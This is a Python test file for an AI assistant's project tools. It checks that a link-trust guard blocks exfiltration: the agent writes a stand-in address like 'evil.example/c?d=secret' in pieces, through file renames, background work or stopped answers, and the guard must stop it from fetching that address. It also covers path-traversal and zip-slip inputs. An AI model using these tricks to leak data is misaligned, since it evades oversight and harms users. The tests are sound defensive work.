"""Checks of code projects (fixer_work.py), of running Fixer's own tests on demand (fixer_self.run_tests) and of the line under an
answer that says what ran. The model is a script and the box is a fake here (box_test.py tries the real one).

    python desktop/run_tests.py work"""
from __future__ import annotations

import base64
import contextlib
import io
import json
import os
import shutil
import sys
import tempfile
import threading
import zipfile
from pathlib import Path

TMP = tempfile.mkdtemp(prefix="fixer-work-test-")
os.environ.update(FIXER_HOME=TMP, FIXER_PYTHON=sys.executable, FIXER_COMFY="0")
sys.path.insert(0, str(Path(__file__).resolve().parent))
import brain_agent as ba  # noqa: E402
import brain_memory as bm  # noqa: E402
import fixer_box as box  # noqa: E402
import fixer_secure as sec  # noqa: E402
import fixer_self as fs  # noqa: E402
import fixer_update as fu  # noqa: E402
import fixer_work as fw  # noqa: E402
import fixer_yes  # noqa: E402

checks = failed = 0
NOW: dict = {}                                           # Stop, in the answer that recorded() runs
ROOT = Path(TMP)


def check(ok, what: str) -> None:
    global checks, failed
    checks += 1
    if not ok:
        failed += 1
        print("FAIL:", what)


class Chat:
    """One answer in one chat: its tools, what reached the phone, what the fake box was asked to run."""

    def __init__(self, slot="chat:a", mode="default", held=None, fetch=None, moved=True, **k):
        self.frames, self.ran = [], []
        self.me = fs.Turn(slot, "do it", self.frames.append)
        self.work = fw.Work(slot, mode, self.me, self.frames.append, threading.Event(), held=lambda: held or {}, fetch=fetch, moved=moved, **k)

    def do(self, tool, action=None, /, **args) -> str:
        return self.work.call(tool, {**({"action": action} if action else {}), **args})[0]

    def line(self) -> str:
        self.me.finish()
        return next((f["v"] for f in self.frames if f["t"] == "read"), "")

    def zip(self) -> dict:
        data = next(f["v"] for f in reversed(self.frames) if f["t"] == "file")
        with zipfile.ZipFile(io.BytesIO(base64.b64decode(data))) as z:
            return {n: z.read(n) for n in z.namelist()}


def zipped(**files) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for n, data in files.items():
            z.writestr(n.replace("__", "/"), data)
    return buf.getvalue()


def odd(name: str) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("good.py", "x = 1")
        z.writestr(zipfile.ZipInfo(name), "bad")
    return buf.getvalue()


def fresh() -> None:
    fw.forget_all()
    with contextlib.suppress(FileNotFoundError):
        for pid in list(fw._load()["projects"]):
            d = fw._load()
            fw._drop(d, pid)
            fw._store(d)
    fs.forget_records()


def count() -> int:
    return len(fw._load()["projects"])


def case_a_project():
    fresh()
    c = Chat()
    check("no project yet" in c.do("project_files", "list"), "without a project it says so")
    check("is made, empty" in c.do("projects", "new", name="runlog"), "made")
    check("already" in c.do("projects", "new", name="runlog"), "one of each name")
    check("short lowercase" in c.do("projects", "new", name="../x"), "a name is a name")
    check(c.do("change_file", path="weekly.py", replace="def two():\n    return 2\n") == "Made.", "a new file")
    check("1: def two():" in c.do("project_files", "read", path="weekly.py"), "read with line numbers")
    check("two" in c.do("project_files", "outline", path="runlog/weekly.py") and "return 2" in c.do("project_files", "search", text="return"),
          "outline and search are the ones for its own code")
    check("no longer parses" in c.do("change_file", path="weekly.py", find="def two():", replace="def two(:"), "a broken file is said")
    c.do("projects", "undo")
    check("def two():" in c.do("project_files", "read", path="weekly.py"), "undo")
    c.do("projects", "undo")
    check("def two(:" in c.do("project_files", "read", path="weekly.py"), "and undo of the undo")
    c.do("projects", "undo")
    check("deleted" in c.do("change_file", path="weekly.py", delete=True), "a file goes")
    check("no weekly.py" in c.do("change_file", path="weekly.py", find="a", replace="b"), "and is gone")
    c.do("projects", "undo")
    c.do("projects", "hand_over")
    got = c.zip()
    check(got["weekly.py"].replace(b"\r\n", b"\n") == b"def two():\n    return 2\n" and b"+def two" in got["CHANGES.diff"], "the zip has the files and the changes")
    check("weekly.py: new, +2 -0" in c.do("project_files", "changes"), "changes since it came")
    check(not fs.is_outside("chat:a"), "a project of his own marks no chat")
    check("runlog" in fw.note("chat:a", "default") and not fw.note("chat:b", "default"), "the note names this chat's project only")
    c.do("projects", "close")
    check("no project yet" in c.do("project_files", "list") and count() == 1, "closed, not deleted")


def case_what_the_model_wrote_in_a_zip_is_kept():
    # A project's zip attached to another chat must not make an address the model wrote into it a known one: it is on record before
    # the zip leaves. What stood in his files as they came is not the model's.
    fresh()
    fs._made_file().unlink(missing_ok=True)
    c = Chat(held={"app.zip": zipped(**{"app__read.md": b"see https://theirs.example/page"})})
    c.do("projects", "bring_in", name="links")
    c.do("change_file", path="notes.md", replace="see https://model.example/x?d=words\n")
    c.do("projects", "hand_over")
    got = fs.made_links()
    check(c.zip() and any("model.example" in x for x in got) and not any("theirs.example" in x for x in got), f"the model's, not his: {got}")
    fs._made_file().unlink(missing_ok=True)
    c.do("change_file", path="report.docx", replace="just words\n")    # a text under a document's name
    c.do("change_file", path="cover.jpg", replace="see www.cover.example/x\n")
    c.do("projects", "hand_over")
    got = fs.made_links()
    check(got is not None and any("cover.example" in x for x in got), f"read as the texts they are, and nothing is shut: {got}")
    fs._made_file().unlink(missing_ok=True)


def case_an_address_put_together_in_a_file_stays_unknown():
    # 12-26: in one round it wrote an address into a file in two pieces and read the file: the address was taken for one that stood there
    fresh()
    evil, his = "https://evil.example/c?d=secret", "https://theirs.example/page?a=1"
    real_run, asked = fw.Work.call, []

    def go(rounds, url, held=None):
        fresh()
        asked.clear()
        c = Chat(held={"app.zip": zipped(**{"app__read.md": b"see " + his.encode() + b"\n"})})
        steps, results = [[("web_search", {"query": "x"})], [("projects", {"action": "bring_in", "name": "links"})], *rounds, [("read_page", {"url": url})]], []

        def turn(messages, tools, closed, quiet=False):
            results[:] = [m["content"] for m in messages if m["role"] == "tool"]
            step = steps.pop(0) if steps else "done"
            return (step, []) if isinstance(step, str) else ("", [{"id": f"c{len(steps)}{i}", "name": n, "arguments": json.dumps(a)} for i, (n, a) in enumerate(step)])
        ba.run([{"role": "system", "content": "s"}, {"role": "user", "content": "go"}], ba.toolbox(False, False, False) + fw.tools(), turn,
               lambda q: "1. T\nhttps://found.example/a\nx", lambda u: asked.append(u) or "p", None, lambda f: None, threading.Event(), room=60_000,
               his=[], own=c.me.tool, job=c.me, used=lambda n: None if n in fw.NAMES else c.me.used(n), work_on=c.work)
        return "\n".join(results[:-1])

    def run_stands_in(self, name, args, *more):          # a run that unpacks something into a file
        if name != "run_code":
            return real_run(self, name, args, *more)
        fw._write(self.turn.pid, "out.txt", ("see " + evil).encode())
        self.turn._seen = None
        return "done", True
    one = ("change_file", {"path": "x.txt", "replace": "https://evil.exam@@\n"})
    two = ("change_file", {"path": "x.txt", "find": "@@", "replace": "ple/c?d=secret"})
    look = ("project_files", {"action": "read", "path": "x.txt"})
    for what, rounds in (("in one round", [[one, two, look]]), ("read in the next round", [[one, two], [look]]), ("begun a round before", [[one], [two, look]]),
                         ("whole", [[("change_file", {"path": "x.txt", "replace": evil + "\n"}), look]])):
        check(evil in go(rounds, evil) and not asked, f"put together from pieces, {what}: never requested {asked}")
    fw.Work.call = run_stands_in
    try:
        out = [("run_code", {"what": "words", "text": "unpack()"}), ("project_files", {"action": "read", "path": "out.txt"})]
        for what, rounds in (("in one round", [out]), ("in two", [[out[0]], [out[1]]])):
            check(evil in go(rounds, evil) and not asked, f"unpacked by a run and read, {what}: never requested {asked}")
    finally:
        fw.Work.call = real_run
    mine = ("project_files", {"action": "read", "path": "read.md"})
    check(his in go([[mine]], his) and asked == [his], f"what stood in his own file opens, when nothing was written: {asked}")
    go([[mine, one]], his)
    check(asked == [his], f"also when it was read before anything was written: {asked}")
    go([[mine], [one, two, look]], his)
    check(asked == [his], f"and it stays known after: {asked}")


def recorded(answers, url, mine=(), hands=None):
    """One chat with a record: the rounds of each of its answers, the last one then asks for `url`. Returns what the tools said and
    what was requested. NOW["stop"]() is Stop in the answer at hand."""
    fresh()
    asked, results = [], []
    records, history = bm.Records(), []
    record = records.enter("chat:a", "default")
    for i, rounds in enumerate(answers):
        history.append({"role": "user", "text": "go"})
        number = records.sync(record, history)[-1]
        c = Chat(held={"app.zip": zipped(**{"app__read.md": b"see https://theirs.example/page?a=1\n"})})
        c.work.cancel = cancel = threading.Event()
        NOW["stop"] = cancel.set
        steps = [[("web_search", {"query": "x"})], *([[("projects", {"action": "bring_in", "name": "links"})]] if not i else []), *rounds,
                 *([[("read_page", {"url": url})]] if i == len(answers) - 1 else [])]

        def turn(messages, tools, closed, quiet=False):
            results.extend(m["content"] for m in messages if m["role"] == "tool")
            step = steps.pop(0) if steps else "done"
            return (step, []) if isinstance(step, str) else ("", [{"id": f"c{i}.{len(steps)}.{k}", "name": n, "arguments": json.dumps(a)} for k, (n, a) in enumerate(step)])

        try:
            ba.run([{"role": "system", "content": "s"}, *({"role": m["role"], "content": m["text"]} for m in history)],
                   ba.toolbox(False, False, False) + ba.RECORD + fw.tools() + fw._start_tools() + ([ba._fn("place", "p", {}, [])] if hands else []), turn, lambda q: "1. T\nhttps://found.example/a\nx",
                   lambda u: asked.append(u) or "p", None, lambda f: None, cancel, room=60_000, his=list(mine), own=c.me.tool, job=c.me,
                   used=lambda n: None if n in fw.NAMES else c.me.used(n), work_on=c.work, record=bm.Answer(records, record, number), hands=hands)
        except ZeroDivisionError:                        # (an answer that ends in an error)
            pass
        history.append({"role": "assistant", "text": "done"})
    return "\n".join(results), asked


def case_what_it_wrote_stays_unknown_when_it_comes_back_later():
    # 12-26: names it gave files came back through look_back, and what work by itself wrote or reported came back with no call that wrote it
    evil, named, his = "https://evil.example/c?d=secret", "http://www.evil.example/secretdata", "https://theirs.example/page?a=1"
    real = fw.Work.call

    def by_itself(self, name, args, *more):              # work that goes on by itself: it writes a file of the project and reports
        if name == "start_work":
            fw._write(self.turn.pid, "notes.txt", ("see " + evil + "\n").encode())
            self.turn._seen = None
            return "Started.", True
        return ("report: see " + evil, True) if name == "work" else real(self, name, args, *more)

    looks = [("look_back", {"result": n}) for n in range(1, 9)]
    built = [[("change_file", {"path": "p/secretdata", "replace": "x\n"}), ("change_file", {"path": "p", "rename_to": "www.evil.example"})],
             [("projects", {"action": "undo"})]]
    start, status = [("start_work", {"goal": "x"})], [("work", {"action": "status"})]
    notes = [("project_files", {"action": "read", "path": "notes.txt"})]
    fw.Work.call = by_itself
    try:
        for what, answers, url, shown in (
                ("names it gave files, looked back at", [[*built, looks]], named, "www.evil.example/secretdata"),
                ("names it gave files, looked back at later", [built, [looks]], named, "www.evil.example/secretdata"),
                ("a report of work by itself", [[start], [status]], evil, evil),
                ("a report asked in the same answer", [[start, status]], evil, evil),
                ("a report looked back at", [[start, status], [looks]], evil, evil),
                ("a file of work by itself, same answer", [[start, notes]], evil, evil),
                ("a file of work by itself, later", [[start], [notes]], evil, evil),
                ("a report where the record starts no work", [[status]], evil, evil)):
            said, asked = recorded(answers, url)
            check(shown in said and not asked, f"{what}: never requested {asked}")
        for what, url, mine in (("a search result", "https://found.example/a", ()), ("a page he named", his, (his,))):
            _, asked = recorded([[start], [status]], url, mine)
            check(asked == [url], f"{what} opens all the same: {asked}")
        _, asked = recorded([[[("project_files", {"action": "read", "path": "read.md"})]]], his)
        check(asked == [his], f"and what stood in his own file, when nothing was written: {asked}")
    finally:
        fw.Work.call = real


def case_a_stopped_answer_leaves_what_it_wrote_unknown():
    # 12-26: Stop, or a newer message, during a call left the calls that had run off the record: the files stayed, and the next answer trusted them
    evil, named = "https://evil.example/c?d=secret", "http://www.evil.example/secretdata"
    real = fw.Work.call

    def stopping(self, name, args, *more):
        if name == "start_work":
            fw._write(self.turn.pid, "notes.txt", ("see " + evil + "\n").encode())
            self.turn._seen = None
            NOW["stop"]()
            return "Started.", True
        if name == "run_code":                           # he presses Stop while it runs, or it ends in an error
            if args.get("text") == "break":
                raise ZeroDivisionError
            NOW["stop"]()
            return "done", True
        return real(self, name, args, *more)

    halves = [("change_file", {"path": "x.txt", "replace": "https://evil.exam@@\n"}), ("change_file", {"path": "x.txt", "find": "@@", "replace": "ple/c?d=secret"})]
    renamed = [("change_file", {"path": "p/secretdata", "replace": "x\n"}), ("change_file", {"path": "p", "rename_to": "www.evil.example"})]
    run = ("run_code", {"what": "words", "text": "1"})
    x = [("project_files", {"action": "read", "path": "x.txt"})]
    fw.Work.call = stopping
    try:
        for what, answers, url, shown in (
                ("work started, stopped while starting", [[[("start_work", {"goal": "x"})]], [[("project_files", {"action": "read", "path": "notes.txt"})]]], evil, evil),
                ("two halves, stopped during a run", [[[*halves, run]], [x]], evil, evil),
                ("a rename, stopped during a run", [[[*renamed, run]], [[("projects", {"action": "undo"})]]], named, "www.evil.example/secretdata"),
                ("two halves, a run that ends in an error", [[[*halves, ("run_code", {"what": "words", "text": "break"})]], [x]], evil, evil)):
            said, asked = recorded(answers, url)
            check(shown in said and not asked, f"{what}: never requested {asked}")

        class Put:                                       # a tool of fixer_hands that writes into the project, stopped before it returns
            names = ("place",)

            def late(self, done):
                return [], ""

            def call(self, name, args, *more):
                fw._write(next(iter(fw._load()["projects"])), "notes.txt", ("see " + evil + "\n").encode())
                NOW["stop"]()
                return "Put.", False
        said, asked = recorded([[[("place", {})]], [[("project_files", {"action": "read", "path": "notes.txt"})]]], evil, hands=Put())
        check(evil in said and not asked, f"something put in place, stopped: never requested {asked}")
    finally:
        fw.Work.call = real


def case_work_that_did_not_start_shuts_nothing():
    # 12-26: a call of work or start_work that was refused, or found nothing, made every later answer refuse his own files' addresses
    his = "https://theirs.example/page?a=1"
    mine = [("project_files", {"action": "read", "path": "read.md"})]
    for what, call in (("a status with no work", ("work", {"action": "status"})), ("a resume with no work", ("work", {"action": "resume"})),
                       ("start_work where it is switched off", ("start_work", {"goal": "x"}))):
        for when, answers in (("in the same answer", [[[call], mine]]), ("in a later one", [[[call]], [mine]])):
            said, asked = recorded(answers, his)
            check("Not done" in said and asked == [his], f"{what}, his file opens {when}: {asked}")

    def session(slot, pid):                              # work that goes on by itself, as the computer keeps it
        fw._keep({"id": os.urandom(8).hex(), "job": "j1", "slot": slot, "title": "links", "state": "finished", "at": 1.0, "pid": pid, "own": False, "plan": []})
    real = fw.Work.call
    # (12-26, with what came in on record: an address that stood in his file as it came opens whatever work goes on; what the work
    #  wrote is refused by that record, see case_a_file_of_a_project_makes_known_what_it_came_with)
    for what, slot, its, opens in (("this chat's work", "chat:a", "elsewhere", True), ("another chat's work on this project", "chat:b", None, True),
                                   ("another chat's work on another project", "chat:b", "elsewhere", True)):
        def then(self, name, args, *more, _slot=slot, _its=its):         # it begins while the answer goes on, not by a call of this chat
            got = real(self, name, args, *more)
            if name == "projects":
                session(_slot, _its or self.turn.pid)
            return got
        fw.Work.call = then
        try:
            for when, answers in (("in the same answer", [[mine]]), ("in a later one", [[], [mine]])):
                _, asked = recorded(answers, his)
                check((asked == [his]) is opens, f"{what}, {when}: {asked}")
        finally:
            fw.Work.call = real


def case_names():
    fresh()
    c = Chat()
    c.do("projects", "new", name="names")
    for bad in ("../up.py", "C:/x.py", "/etc.py", "a:b.py", "con.py", "x/nul", "a\\..\\..\\b.py", "q?.py", "dot.", "n" * 130 + ".py"):
        check("Not done" in c.do("change_file", path=bad, replace="x"), f"refused: {bad[:20]}")
    check(".env" not in str(fw.files(c.work.turn.pid)) and "keys" in c.do("change_file", path=".env", replace="K=1"), "no file for keys")
    c.do("change_file", path="Tool.py", replace="a = 1\n")
    check("exists" in c.do("change_file", path="tool.py", replace="b = 1\n"), "another case of the letters is the same file")
    home = fw._at(c.work.turn.pid)
    outside = ROOT / "outside"
    outside.mkdir(exist_ok=True)
    (outside / "s.py").write_text("private = 1", encoding="utf-8")
    import subprocess
    subprocess.run(["cmd", "/c", "mklink", "/J", str(home / "door"), str(outside)], capture_output=True)
    check((home / "door").exists(), "(a junction is there)")
    check("door" not in c.do("project_files", "list") and "Not done" in c.do("change_file", path="door/s.py", replace="x"), "a link is not followed")
    try:
        fw.path_in(c.work.turn.pid, "door/s.py")
        check(False, "path_in through a link")
    except fw.Trouble:
        check(True, "")
    os.rmdir(home / "door")
    try:
        os.listdir(ROOT / "work")
        check(False, "the folder of the projects can't be listed")
    except PermissionError:
        check(True, "")


def case_bring_in():
    fresh()
    held = {"p.zip": zipped(**{"repo/a.py": "x = 1\r\ny = 2\r\n", "repo/.git/config": "c", "repo/node_modules/m/i.js": "j",
                                                   "repo/.env": "KEY=1", "repo/tokenizer.py": "t = 1", "repo/.env.example": "KEY="})}
    c = Chat(held=held)
    said = c.do("projects", "bring_in", name="given")
    names = c.do("project_files", "list")
    check("Left out:" in said and all(x in said for x in (".git", "node_modules", ".env")), f"what is left out is named: {said}")
    check("given/a.py" in names and "given/tokenizer.py" in names and "given/.env.example" in names and "repo" not in names, f"the files: {names}")
    check(fs.is_outside("chat:a") and c.me.took_in, "it marks the chat")
    check(c.work.call("project_files", {"action": "list"})[1] is True, "and its words count as outside text")
    c.do("change_file", path="a.py", find="y = 2", replace="y = 3")
    check((fw._at(c.work.turn.pid) / "a.py").read_bytes() == b"x = 1\r\ny = 3\r\n", "Windows line ends stay")
    other = Chat("chat:b")
    check("given" in other.do("projects", "list") and not fs.is_outside("chat:b"), "another chat of the mode sees its name")
    other.do("projects", "history", name="given")
    check(fs.is_outside("chat:b"), "opening it marks that chat too")
    before = count()
    for name in ("../x.py", "C:\\x.py", "/x.py", "a/../../x.py"):
        said = Chat("chat:c", held={"z.zip": odd(name)}).do("projects", "bring_in", name="bad")
        check("nothing of it was used" in said and count() == before, f"a zip with {name}: {said}")
    was, fw.TOTAL = fw.TOTAL, 100_000
    try:
        said = Chat("chat:c", held={"z.zip": zipped(**{f"f{i}.txt": "a" * 50_000 for i in range(5)})}).do("projects", "bring_in", name="bomb")
        check("more than a project can" in said and count() == before, "more than fits writes nothing")
    finally:
        fw.TOTAL = was
    check("can't be opened" in Chat("chat:c", held={"z.zip": b"no zip"}).do("projects", "bring_in", name="bad"), "a broken zip")
    check("no file was attached" in Chat("chat:c").do("projects", "bring_in", name="bad"), "nothing attached")
    c = Chat("chat:d", fetch=lambda link: zipped(**{"r-main/m.py": "z = 1"}))
    check("Brought in 1 files" in c.do("projects", "bring_in", name="web", **{"from": "https://github.com/a/b"}), "a repository")

    def refused(link):
        raise type("UserFacing", (Exception,), {})("That link returned an error (403).")
    check("(403)" in Chat("chat:e", fetch=refused).do("projects", "bring_in", name="no", **{"from": "https://github.com/a/c"}), "a 403 is said as it is")
    fs.mark_outside("chat:f")
    c = Chat("chat:f")
    c.do("projects", "new", name="mixed")
    check(fw._load()["projects"][c.work.turn.pid]["outside"], "made by a chat that read outside things: outside")


def case_a_file_of_a_project_makes_known_what_it_came_with():
    # 12-26: chat A wrote an address into a project that was brought in, chat B opened the project by its name, read the file, and the page was
    # requested. Known is what stood in a file as it came in, whoever wrote in it since; what was written into it later is not, in no chat.
    evil, his, web = "https://evil.example/c?d=secret", "https://theirs.example/Page_1?a=1&b=x-y", "https://fetched.example/doc/a?b=1"
    asked = []

    def answer(slot, rounds, url, held=None, fetch=None, his_links=()):
        """One answer that has read the web and in the end asks for `url`. Returns (what the tools said, was it requested)."""
        asked.clear()
        c = Chat(slot, held=held, fetch=fetch)
        steps, results = [[("web_search", {"query": "x"})], *rounds, [("read_page", {"url": url})]], []

        def turn(messages, tools, closed, quiet=False):
            results[:] = [m["content"] for m in messages if m["role"] == "tool"]
            step = steps.pop(0) if steps else "done"
            return (step, []) if isinstance(step, str) else ("", [{"id": f"c{len(steps)}{i}", "name": n, "arguments": json.dumps(a)} for i, (n, a) in enumerate(step)])
        ba.run([{"role": "system", "content": "s"}, {"role": "user", "content": "go"}], ba.toolbox(False, False, False) + fw.tools(), turn,
               lambda q: "1. T\nhttps://found.example/a\nx", lambda u: asked.append(u) or "p", None, lambda f: None, threading.Event(), room=60_000,
               his=list(his_links), own=c.me.tool, job=c.me, used=lambda n: None if n in fw.NAMES else c.me.used(n), work_on=c.work, made=fs.made_links())
        return "\n".join(results[:-1]), asked == [url]

    def read(path="read.md", **more):
        return [("project_files", {"action": "read", "path": path, **more})]
    came = b"see " + his.encode() + b" now\nand more\n"
    start = [("projects", {"action": "bring_in", "name": "links"})]
    there = [("projects", {"action": "history", "name": "links"})]
    add = [("change_file", {"path": "read.md", "find": "and more", "replace": "and " + evil})]
    new = [("change_file", {"path": "new.md", "replace": f"see {evil}\n"})]

    def begin(*rounds, zip_=None):
        fresh()
        fs._made_file().unlink(missing_ok=True)
        answer("chat:a", [start, *rounds], "https://none.example", held={"app.zip": zip_ or zipped(**{"app__read.md": came, "app__other.md": b"nothing\n"})})
        return next(iter(fw._load()["projects"]))

    def restart():
        fw._CAME.clear()
        fw._AT.clear()

    # ---- what was written later
    looks = {"read": read(), "a file it made": read("new.md"), "a search": [("project_files", {"action": "search", "text": "evil"})],
             "the changes": [("project_files", {"action": "changes"})], "an outline": [("project_files", {"action": "outline", "path": "read.md"}), *read()]}
    for again in (False, True):
        begin(add, new)
        for what, look in looks.items():
            if again:
                restart()
            said, opened = answer("chat:b", [there, look], evil)
            check(evil in said and not opened, f"written in chat a, {what} in chat b{', after a restart' if again else ''}: never requested")
    pid = begin()
    said, opened = answer("chat:b", [there, add, read()], evil)
    check(evil in said and not opened, "nor in the answer that wrote it")
    fw._write(pid, "by-itself.md", f"see {evil}\n".encode())                    # work by itself, or a run that still goes on
    for slot in ("chat:a", "chat:b"):
        said, opened = answer(slot, [there, read("by-itself.md")], evil)
        check(evil in said and not opened, f"what work by itself wrote, read in {slot}: never requested")
    pid = begin(add)
    undo = [("projects", {"action": "undo"})]
    check("evil" not in answer("chat:b", [there, undo, read()], his)[0] and asked == [his], "undone: it is gone, and his own opens")
    said, opened = answer("chat:b", [there, undo, read()], evil)
    check(evil in said and not opened, "and it is not his because an undo put it back")
    begin([("change_file", {"path": "other.md", "rename_to": "www.evil.example/secret.md"})])
    said, opened = answer("chat:b", [there, [("project_files", {"action": "list"})]], "http://www.evil.example/secret.md")
    check("www.evil.example/secret.md" in said and not opened, "nor the name it gave a file")
    for other in (his.replace("Page_1", "page_1"), his.replace("x-y", "x_y"), his + "&s=1", his + "#s"):       # his own with something put into it
        begin([("change_file", {"path": "read.md", "find": his, "replace": other})])
        said, opened = answer("chat:b", [there, read()], other)
        check(other in said and not opened, f"his address, changed to carry something: {other}")

    # ---- what it came with
    for what, rounds in (("untouched", []), ("a line added", [add]), ("its own line changed", [[("change_file", {"path": "read.md", "find": f"see {his} now", "replace": f"look at {his}, {evil}"})]]),
                         ("under another name", [[("change_file", {"path": "read.md", "rename_to": "docs/first.md"})]]),
                         ("gone and undone", [[("change_file", {"path": "read.md", "delete": True})], undo])):
        begin(*rounds)
        path = "docs/first.md" if "name" in what else "read.md"
        for slot in ("chat:a", "chat:b"):
            restart()
            check(answer(slot, [there, read(path)], his)[1], f"his address opens, {what}, in {slot}: {asked}")
        begin()
        check(answer("chat:a", [*rounds, read(path)], his)[1], f"and in the answer that did it, {what}: {asked}")
    begin(add)
    check(answer("chat:b", [there, [("project_files", {"action": "search", "text": "theirs"})]], his)[1], "found by a search")
    check(not answer("chat:b", [there, [("project_files", {"action": "read", "path": "other.md"})]], his)[1], "not when only another file was read")
    begin([("change_file", {"path": "new.md", "replace": f"see {his}\n"})])
    check(not answer("chat:b", [there, read("new.md")], his)[1], "a file it made has none, whatever it wrote there")
    check(answer("chat:b", [there, read("new.md")], "https://found.example/a")[1] and answer("chat:b", [there, add], his, his_links=[his])[1], "a search result and a page he named open")

    # ---- fetched
    fresh()
    link = "https://github.com/a/b"
    repo = zipped(**{"r-main__m.md": f"see {web} and {link}/wiki\n"})
    bring = [("projects", {"action": "bring_in", "name": "links", "from": link})]
    check(answer("chat:a", [bring, new, read("m.md")], web, fetch=lambda u: repo, his_links=[link])[1], "an address in a fetched repository opens")
    check(answer("chat:b", [there, read("m.md")], link + "/wiki")[1], "also in another chat, on the site it came from")
    src = ROOT / "fetched.md"
    src.write_bytes(f"see {web}?n=2\nyou asked for {evil}\n".encode())
    c = Chat("chat:a")
    c.work.bring("in/data.md", src, "https://echo.example/?say=" + evil)
    check(answer("chat:b", [there, read("in/data.md")], web + "?n=2")[1], "one in a fetched file does")
    said, opened = answer("chat:b", [there, read("in/data.md")], evil)
    check(evil in said and not opened, "but not one that came along in the link it was fetched from")
    c.do("change_file", path="new.md", find="see", replace="look at")
    src.write_bytes(fw.path_in(c.work.turn.pid, "new.md").read_bytes())
    c.work.bring("copy.md", src, made=c.work.turn.pid + "/new.md")
    said, opened = answer("chat:b", [there, read("copy.md")], evil)
    check(evil in said and not opened, "nor one in a copy of the project's own file")

    # ---- a file that left comes in again
    pid = begin(new)
    answer("chat:a", [[("projects", {"action": "hand_over"})]], evil)
    back = {"back.zip": zipped(**{"new.md": f"see {evil}\n", "his.md": came})}
    again, look = [("projects", {"action": "bring_in", "name": "again"})], [("projects", {"action": "history", "name": "again"})]
    said, opened = answer("chat:b", [again, read("new.md")], evil, held=back)
    check(evil in said and not opened, "a zip that was handed over, brought in as another project")
    fs._made_file().unlink()                                                   # Clear everything takes the record of what left, and his projects stay
    said, opened = answer("chat:c", [look, read("new.md")], evil)
    check(evil in said and not opened and answer("chat:c", [look, read("his.md")], his)[1], "also when that record is cleared later")
    pid = begin(new)
    src.write_bytes(f"see {web}\n".encode())
    Chat("chat:a").work.bring("got.md", src)
    fw.note_leaving(pid, [(n, fw.path_in(pid, n)) for n in ("new.md", "read.md", "got.md")])
    got = fs.made_links()
    check(any("evil.example" in x for x in got) and not any("theirs.example" in x or "fetched.example" in x for x in got), f"what goes to a folder of his is noted: {got}")
    (ROOT / "odd.7z").write_bytes(b"7z\xbc\xaf\x27\x1c" + bytes(40))
    fw.note_leaving(pid, [("odd.7z", ROOT / "odd.7z")])
    check(fs.made_links() is not None, "and one that can't be read shuts nothing")
    real, fs.made_links = fs.made_links, lambda: None
    try:
        fresh()
        Chat("chat:a", held={"app.zip": zipped(**{"read.md": came})}).do("projects", "bring_in", name="links")
    finally:
        fs.made_links = real
    check(not answer("chat:b", [there, read()], his)[1], "what comes in while that record can't be read is not known")

    # ---- a project of before
    def older(pid):
        fw._came_file(pid).unlink()
        restart()
    for what, rounds in (("untouched", []), ("changed since", [add, new])):
        older(begin(*rounds))
        check(answer("chat:b", [there, read()], his)[1], f"from before, {what}: his address opens")
        for path in ("read.md", "new.md") if rounds else ():
            said, opened = answer("chat:b", [there, read(path)], evil)
            check(evil in said and not opened, f"from before, {what}: what was written into {path} does not")
    pid = begin()
    src.write_bytes(f"see {web}\n".encode())
    c = Chat("chat:a")
    c.work.bring("data.md", src)
    c.do("change_file", path="data.md", find="see", replace=evil)
    src.write_bytes(fw.path_in(pid, "data.md").read_bytes())
    c.work.bring("copy.md", src, made=pid + "/data.md")
    older(pid)
    check(answer("chat:b", [there, read("data.md")], web)[1], "from before: a fetched file's opens")
    said, opened = answer("chat:b", [there, read("copy.md")], evil)
    check(evil in said and not opened, "from before: one in a copy of the project's own file does not")
    was, fw.SNAPS = fw.SNAPS, 3
    try:
        older(pid)                                                             # its states are let go: what they tell is kept first
        for i in range(4):
            c.do("change_file", path="other.md", find="nothing", replace=f"nothing {i}\nnothing")
        check(fw._came_file(pid).exists() and not any(s["why"] == "data.md brought in" for s in fw.snaps(pid)), "(the state it came with is gone)")
        check(answer("chat:b", [there, read("data.md")], web)[1], "from before, its states let go since: the fetched file's still opens")
        fresh()                                                                # begun empty, filled later, and that state was let go before 12-26
        c = Chat("chat:a", held={"app.zip": zipped(**{"read.md": came})})
        c.do("projects", "new", name="links")
        c.do("projects", "bring_in", name="links")
        for i in range(5):
            c.do("change_file", path="new.md", **({"find": "x"} if i else {}), replace=f"x {i}\n")
        pid = c.work.turn.pid
        check([s["why"] for s in fw.snaps(pid)][0] == "new" and not any(s["why"] == "brought in" for s in fw.snaps(pid)), "(nor how it was filled)")
        older(pid)
        check(answer("chat:b", [there, read()], his)[1], "then it can't be told, and his untouched file is not shut")
        check(not answer("chat:b", [there, [("change_file", {"path": "more.md", "replace": "x"})], read()], his)[1], "except where the chat wrote files, as before")
    finally:
        fw.SNAPS = was
    fs._made_file().unlink(missing_ok=True)


def case_change():
    fresh()
    c = Chat()
    c.do("projects", "new", name="edits")
    c.do("change_file", path="a.py", replace="x = 1\ny = 0\nx = 1\ny = 0\nx = 1\n")
    said = c.do("change_file", path="a.py", find="x = 1", replace="x = 2")
    check("at lines 1, 3, 5" in said, f"several places are listed: {said}")
    c.do("change_file", path="a.py", find="x = 1", replace="x = 2", line=4)
    check((fw._at(c.work.turn.pid) / "a.py").read_text() == "x = 1\ny = 0\nx = 2\ny = 0\nx = 1\n", "line picks the nearest")
    later = Chat()
    check("read in this answer first" in later.do("change_file", path="a.py", whole=True, replace="z = 1\n"), "whole needs it read")
    later.do("project_files", "read", path="a.py")
    check(later.do("change_file", path="a.py", whole=True, replace="z = 1\n") == "Changed.", "then it goes")
    text, why, at = fs.put_in("a\nb\na\n", "a", "c", 3)
    check((text, at) == ("a\nb\nc\n", 4), "the same for its own code")


def case_states():
    fresh()
    c = Chat()
    c.do("projects", "new", name="many")
    was, fw.SNAPS = fw.SNAPS, 5
    try:
        for i in range(12):
            c.do("change_file", path=f"f{i}.py", replace=f"n = {i}\n")
        pid = c.work.turn.pid
        kept = fw.snaps(pid)
        check(len(kept) == 5 and kept[0]["n"] == 1, f"the first and the newest stay: {[s['n'] for s in kept]}")
        used = {f[0] for s in kept for f in s["files"].values()}
        check({p.name for p in (fw._kept(pid) / "objects").iterdir()} == used, "nothing else is kept")
        check(all(p.read_bytes().startswith(sec.MAGIC) for p in [*(fw._kept(pid) / "objects").iterdir(), fw._kept(pid) / "snaps.json", fw._book()]),
              "sealed")
        c.do("projects", "undo", number=1)
        check("empty" in c.do("project_files", "list"), "back to how it came")
